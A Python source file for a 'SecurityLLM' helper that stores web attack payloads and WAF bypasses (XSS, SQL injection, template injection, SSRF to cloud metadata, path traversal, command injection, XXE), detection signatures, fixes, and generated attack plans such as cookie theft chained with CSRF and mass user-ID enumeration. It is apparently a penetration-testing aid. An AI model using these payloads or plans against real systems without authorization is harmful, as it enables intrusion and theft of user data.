import json
import os
import re
import time
from typing import Dict, List, Any


class SecurityLLM:
    """Security-specific LLM that thinks like a hacker.
    
    Instead of building an LLM from scratch, we:
    1. Collect security knowledge from our data
    2. Create a knowledge base
    3. Use it to enhance LLM responses
    4. Make the AI think like a security researcher
    """

    def __init__(self, data_dir="datasets"):
        self.data_dir = data_dir
        self.knowledge_base = {}
        self.attack_patterns = {}
        self.vuln_signatures = {}
        self.payload_library = {}
        self._build_knowledge_base()

    def _build_knowledge_base(self):
        """Build security knowledge base from collected data."""
        print("  Building security knowledge base...")

        # Load all JSON datasets
        for fname in os.listdir(self.data_dir):
            if not fname.endswith('.json') or fname == 'seed_patterns.json':
                continue
            path = os.path.join(self.data_dir, fname)
            try:
                with open(path, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                if isinstance(data, list):
                    for r in data:
                        self._process_record(r)
            except:
                pass

        # Build attack patterns
        self._build_attack_patterns()
        
        # Build vulnerability signatures
        self._build_vuln_signatures()
        
        # Build payload library
        self._build_payload_library()

        print(f"    Knowledge base: {len(self.knowledge_base)} entries")
        print(f"    Attack patterns: {len(self.attack_patterns)}")
        print(f"    Vuln signatures: {len(self.vuln_signatures)}")
        print(f"    Payload library: {len(self.payload_library)}")

    def _process_record(self, record: dict):
        """Process a single record into knowledge."""
        vuln_type = str(record.get('vulnerability', record.get('type', record.get('label', '')))).lower()
        payload = record.get('payload', record.get('body', ''))
        desc = record.get('description', record.get('title', ''))
        
        if vuln_type and vuln_type not in self.knowledge_base:
            self.knowledge_base[vuln_type] = {
                'type': vuln_type,
                'payloads': [],
                'descriptions': [],
                'detections': [],
                'bypasses': [],
            }
        
        if vuln_type and vuln_type in self.knowledge_base:
            if payload and len(str(payload)) > 3:
                self.knowledge_base[vuln_type]['payloads'].append(str(payload)[:200])
            if desc:
                self.knowledge_base[vuln_type]['descriptions'].append(str(desc)[:200])

    def _build_attack_patterns(self):
        """Build attack pattern database."""
        self.attack_patterns = {
            'xss': {
                'patterns': ['<script', 'onerror=', 'onload=', 'javascript:', 'alert('],
                'payloads': [
                    '<script>alert(1)</script>',
                    '"><img src=x onerror=alert(1)>',
                    '<svg/onload=alert(1)>',
                    "'-alert(1)-'",
                    '{{7*7}}',
                ],
                'bypasses': [
                    '<details open ontoggle=alert(1)>',
                    '<iframe src=javascript:alert(1)>',
                    'String.fromCharCode(97,108,101,114,116,40,49,41)',
                ],
                'impact': 'Steal cookies, redirect users, deface pages',
                'fix': 'Sanitize input, use CSP, escape output',
            },
            'sqli': {
                'patterns': ["' OR '1'='1", 'UNION SELECT', 'SLEEP(', 'BENCHMARK('],
                'payloads': [
                    "' OR '1'='1",
                    "' UNION SELECT NULL--",
                    "1; WAITFOR DELAY '0:0:5'--",
                    "' AND SLEEP(5)--",
                ],
                'bypasses': [
                    "' OR 1=1--+",
                    "' /*!UNION*/ /*!SELECT*/ NULL--",
                    "1'%0AAND%0ASLEEP(5)--",
                ],
                'impact': 'Extract database, bypass auth, RCE',
                'fix': 'Use parameterized queries, ORM',
            },
            'ssti': {
                'patterns': ['{{7*7}}', '${7*7}', '<%= 7*7 %>', '#{7*7}'],
                'payloads': [
                    '{{7*7}}',
                    '${7*7}',
                    '<%= 7*7 %>',
                    '{{config}}',
                    '{{self.__class__.__mro__}}',
                ],
                'bypasses': [
                    "{{request.args.x}}",
                    "{{request|attr('application')|attr('__globals__')}}",
                    "<#assign ex=\"freemarker.template.utility.Execute\"?new()>",
                ],
                'impact': 'Remote Code Execution, full server compromise',
                'fix': 'Never render user input in templates, use sandbox',
            },
            'ssrf': {
                'patterns': ['169.254.169.254', 'metadata.google.internal', 'localhost'],
                'payloads': [
                    'http://169.254.169.254/latest/meta-data/',
                    'http://metadata.google.internal/',
                    'http://127.0.0.1',
                    'file:///etc/passwd',
                ],
                'bypasses': [
                    'http://[::ffff:169.254.169.254]',
                    'http://0x7f000001',
                    'http://0177.0.0.1',
                ],
                'impact': 'Access internal services, cloud credentials',
                'fix': 'Whitelist URLs, block internal IPs',
            },
            'idor': {
                'patterns': ['id=1', 'user_id=', 'account=', '/api/user/'],
                'payloads': [
                    'Change id=1 to id=2',
                    'Enumerate /api/users/1 through /api/users/10000',
                ],
                'bypasses': [
                    'Use UUID instead of sequential IDs',
                    'Try different ID formats (hex, base64)',
                ],
                'impact': 'Access other users\' data',
                'fix': 'Server-side authorization checks',
            },
            'auth_bypass': {
                'patterns': ['admin/admin', 'root/root', 'default credentials'],
                'payloads': [
                    'Cookie: role=admin',
                    'Cookie: user_id=1',
                    'JWT alg:none bypass',
                    'Default credentials: admin/admin',
                ],
                'bypasses': [
                    'Change cookie values via DevTools',
                    'Remove JWT signature',
                    'Try common passwords',
                ],
                'impact': 'Full account takeover',
                'fix': 'Server-side auth validation, strong sessions',
            },
        }

    def _build_vuln_signatures(self):
        """Build vulnerability detection signatures."""
        self.vuln_signatures = {
            'xss_reflected': {
                'detection': 'Payload appears in response without encoding',
                'severity': 'HIGH',
                'confidence': 0.9,
            },
            'sqli_error': {
                'detection': 'SQL error messages in response',
                'severity': 'CRITICAL',
                'confidence': 0.95,
            },
            'ssti_confirmed': {
                'detection': 'Template expression evaluated (7*7=49)',
                'severity': 'CRITICAL',
                'confidence': 0.95,
            },
            'ssrf_confirmed': {
                'detection': 'Internal service response returned',
                'severity': 'CRITICAL',
                'confidence': 0.95,
            },
            'idor_confirmed': {
                'detection': 'Other user\'s data accessible',
                'severity': 'HIGH',
                'confidence': 0.9,
            },
            'csrf_missing': {
                'detection': 'POST form without CSRF token',
                'severity': 'HIGH',
                'confidence': 0.85,
            },
            'info_leak': {
                'detection': 'Server version, stack traces, debug info',
                'severity': 'MEDIUM',
                'confidence': 0.8,
            },
        }

    def _build_payload_library(self):
        """Build payload library organized by type."""
        self.payload_library = {
            'xss_basic': ['<script>alert(1)</script>', '"><img src=x onerror=alert(1)>'],
            'xss_advanced': ['<details open ontoggle=alert(1)>', '<iframe src=javascript:alert(1)>'],
            'sqli_basic': ["' OR '1'='1", "' UNION SELECT NULL--"],
            'sqli_blind': ["' AND SLEEP(5)--", "' AND 1=1--"],
            'ssti_jinja': ['{{7*7}}', '{{config}}', '{{self.__class__.__mro__}}'],
            'ssti_twig': ['{{7*7}}', '{{_self}}'],
            'ssrf_aws': ['http://169.254.169.254/latest/meta-data/'],
            'ssrf_gcp': ['http://metadata.google.internal/'],
            'auth_cookie': ['Cookie: role=admin', 'Cookie: user_id=1'],
            'auth_jwt': ['alg:none bypass', 'RS256->HS256 key confusion'],
            'path_traversal': ['../../../etc/passwd', '..\\..\\..\\windows\\system32\\config\\sam'],
            'command_inject': ['; whoami', '| whoami', '`whoami`'],
            'xxe': ['<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'],
            'open_redirect': ['https://evil.com', '//evil.com', 'javascript:alert(1)'],
        }

    def think_about_vulnerability(self, vuln_type: str, context: str = "") -> str:
        """Think about a specific vulnerability type."""
        knowledge = self.knowledge_base.get(vuln_type, {})
        attack = self.attack_patterns.get(vuln_type, {})
        
        if not knowledge and not attack:
            return f"No knowledge about {vuln_type}"

        parts = []
        parts.append(f"## {vuln_type.upper()} Analysis\n")
        
        if attack.get('impact'):
            parts.append(f"**Impact:** {attack['impact']}")
        if attack.get('fix'):
            parts.append(f"**Fix:** {attack['fix']}")
        
        if attack.get('payloads'):
            parts.append(f"\n**Test Payloads:**")
            for p in attack['payloads'][:5]:
                parts.append(f"  - `{p}`")
        
        if attack.get('bypasses'):
            parts.append(f"\n**WAF Bypasses:**")
            for b in attack['bypasses'][:3]:
                parts.append(f"  - `{b}`")
        
        if context:
            parts.append(f"\n**Context:** {context[:200]}")
            parts.append(f"\n**Recommendation:** Based on the context, try the payloads above and check if they are reflected in the response.")

        return "\n".join(parts)

    def generate_attack_plan(self, findings: list) -> list:
        """Generate attack plan based on findings."""
        plan = []
        
        for finding in findings:
            vuln_type = finding.get('type', '').lower()
            attack = self.attack_patterns.get(vuln_type, {})
            
            if attack:
                plan.append({
                    'vulnerability': vuln_type,
                    'impact': attack.get('impact', 'Unknown'),
                    'next_steps': attack.get('payloads', [])[:3],
                    'bypasses': attack.get('bypasses', [])[:2],
                    'fix': attack.get('fix', 'Unknown'),
                })
        
        # Generate chain suggestions
        found_types = [f.get('type', '').lower() for f in findings]
        
        if 'xss' in found_types and 'csrf_missing' in found_types:
            plan.append({
                'vulnerability': 'CHAIN: XSS + CSRF',
                'impact': 'Full account takeover via cookie theft + forged requests',
                'next_steps': [
                    'Inject XSS to steal cookies',
                    'Craft CSRF attack using stolen cookies',
                    'Change victim password',
                ],
                'bypasses': ['Use XSS to bypass CSRF protection'],
                'fix': 'Implement CSP + CSRF tokens + HttpOnly cookies',
            })
        
        if 'idor' in found_types and 'info_leak' in found_types:
            plan.append({
                'vulnerability': 'CHAIN: IDOR + Info Leak',
                'impact': 'Mass data extraction',
                'next_steps': [
                    'Enumerate all user IDs',
                    'Extract sensitive data for each user',
                    'Build complete user database',
                ],
                'bypasses': ['Try different ID formats'],
                'fix': 'Server-side authorization + data minimization',
            })
        
        return plan

    def explain_finding(self, finding: dict) -> str:
        """Explain a finding in detail."""
        vuln_type = finding.get('type', 'unknown')
        detail = finding.get('detail', '')
        
        explanation = self.think_about_vulnerability(vuln_type, detail)
        
        # Add specific context
        if finding.get('payload'):
            explanation += f"\n\n**Payload used:** `{finding['payload']}`"
        if finding.get('confidence'):
            explanation += f"\n**Confidence:** {finding['confidence']*100:.0f}%"
        if finding.get('url'):
            explanation += f"\n**URL:** {finding['url']}"
        
        return explanation

    def get_stats(self) -> dict:
        """Get knowledge base statistics."""
        total_payloads = sum(len(v.get('payloads', [])) for v in self.knowledge_base.values())
        total_patterns = sum(len(v) for v in self.attack_patterns.values())
        total_sigs = len(self.vuln_signatures)
        
        return {
            'knowledge_entries': len(self.knowledge_base),
            'attack_patterns': len(self.attack_patterns),
            'vuln_signatures': total_sigs,
            'payload_library_types': len(self.payload_library),
            'total_payloads': total_payloads + sum(len(v) for v in self.payload_library.values()),
        }
